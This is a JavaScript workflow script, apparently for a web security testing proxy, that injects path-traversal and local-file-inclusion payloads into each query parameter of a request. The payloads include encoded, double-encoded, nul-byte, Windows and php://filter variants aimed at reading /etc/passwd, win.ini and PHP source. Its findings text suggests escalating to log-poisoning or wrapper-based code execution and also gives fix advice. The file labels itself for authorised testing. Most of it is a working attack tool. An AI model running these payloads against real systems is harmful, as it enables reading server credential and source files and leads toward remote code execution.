/**
 * ============================================================================
 *  ACTIVE WORKFLOW — Path Traversal / LFI Prober
 * ============================================================================
 *  WHAT IT DOES
 *    Injects directory-traversal sequences into each query parameter to try to
 *    read well-known files (/etc/passwd on *nix, win.ini on Windows). It covers
 *    plain, encoded, double-encoded and nul-byte variants and checks the
 *    response body for file signatures.
 *
 *  HOW TO RUN
 *    Right-click request -> Run workflow -> Path Traversal Prober.
 *    Build: Active Start -> Javascript(this) -> Active End.
 *
 *  ⚠ Authorised targets only. Reads server files if vulnerable.
 *
 *  @param {HttpInput} input
 *  @param {SDK} sdk
 * ============================================================================
 */
export async function run({ request }, sdk) {
  if (!request) { sdk.console.log("Traversal Prober: no request."); return; }

  const bodyToString = (body) => {
    if (!body) return "";
    try { if (typeof body.toText === "function") return body.toText(); } catch (e) {}
    try { if (typeof body.toRaw === "function") return sdk.asString(body.toRaw()); } catch (e) {}
    try { return sdk.asString(body); } catch (e) {}
    return String(body);
  };

  // Signatures proving we read a system file.
  const PASSWD = /root:.*:0:0:/;              // /etc/passwd
  const WININI = /\[(fonts|extensions|mci extensions|files)\]/i; // win.ini
  const PHP_SRC = /<\?php/;                    // source via php filter wrappers

  const payloads = [
    `../../../../../../etc/passwd`,
    `....//....//....//....//etc/passwd`,            // filter bypass (strip "../")
    `..%2f..%2f..%2f..%2f..%2fetc%2fpasswd`,         // url-encoded
    `%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd`,
    `..%252f..%252f..%252fetc%252fpasswd`,           // double-encoded
    `/etc/passwd`,                                   // absolute path
    `../../../../../../etc/passwd%00`,               // nul-byte (old PHP)
    `..\\..\\..\\..\\..\\windows\\win.ini`,          // Windows
    `..%5c..%5c..%5c..%5cwindows%5cwin.ini`,
    `php://filter/convert.base64-encode/resource=index.php`, // LFI source read
  ];

  const sendWithParam = async (paramName, payload) => {
    const spec = request.toSpec();
    const query = request.getQuery() || "";
    const parts = query.split("&").filter(Boolean);
    let replaced = false;
    const rebuilt = parts.map((p) => {
      const eq = p.indexOf("=");
      const name = eq === -1 ? p : p.slice(0, eq);
      if (name === paramName) { replaced = true; return name + "=" + encodeURIComponent(payload); }
      return p;
    });
    if (!replaced) rebuilt.push(paramName + "=" + encodeURIComponent(payload));
    const newQuery = rebuilt.join("&");
    try { spec.setQuery(newQuery); }
    catch (e) { try { spec.setPath(request.getPath() + "?" + newQuery); } catch (e2) {} }
    return sdk.requests.send(spec);
  };

  const query = request.getQuery() || "";
  const names = query.split("&").filter(Boolean).map((p) => (p.indexOf("=") === -1 ? p : p.slice(0, p.indexOf("="))));
  if (!names.length) { sdk.console.log("Traversal Prober: no query params."); return; }

  for (const name of names) {
    for (const p of payloads) {
      let res;
      try { res = await sendWithParam(name, p); } catch (e) { continue; }
      const body = bodyToString(res.response.getBody());
      let hit = null;
      if (PASSWD.test(body)) hit = "/etc/passwd (root:...:0:0:)";
      else if (WININI.test(body)) hit = "Windows win.ini";
      else if (/base64-encode/.test(p) && /^[A-Za-z0-9+/=\s]{40,}$/.test(body.trim().slice(0, 200))) hit = "base64 source via php filter";
      if (hit) {
        sdk.console.log(`[Traversal] param "${name}" read ${hit} via ${p}`);
        await sdk.findings.create({
          title: `Path traversal / LFI — param "${name}"`,
          description:
            `Param "${name}" on ${request.getPath()} (${request.getHost()}) returned ${hit} when injected with:\n  ${p}\n\n` +
            `Escalate: read source/config, then look for log-poisoning or wrapper-based RCE (see ` +
            `vulnerabilities/path-traversal.md). Fix: canonicalise paths, allow-list filenames, never ` +
            `concatenate user input into file paths.`,
          reporter: "Active: Path Traversal Prober",
          request: res.request,
        });
        return;
      }
    }
  }
  sdk.console.log("Traversal Prober: no file-read confirmed. Try other params / POST body / wordlists.");
}
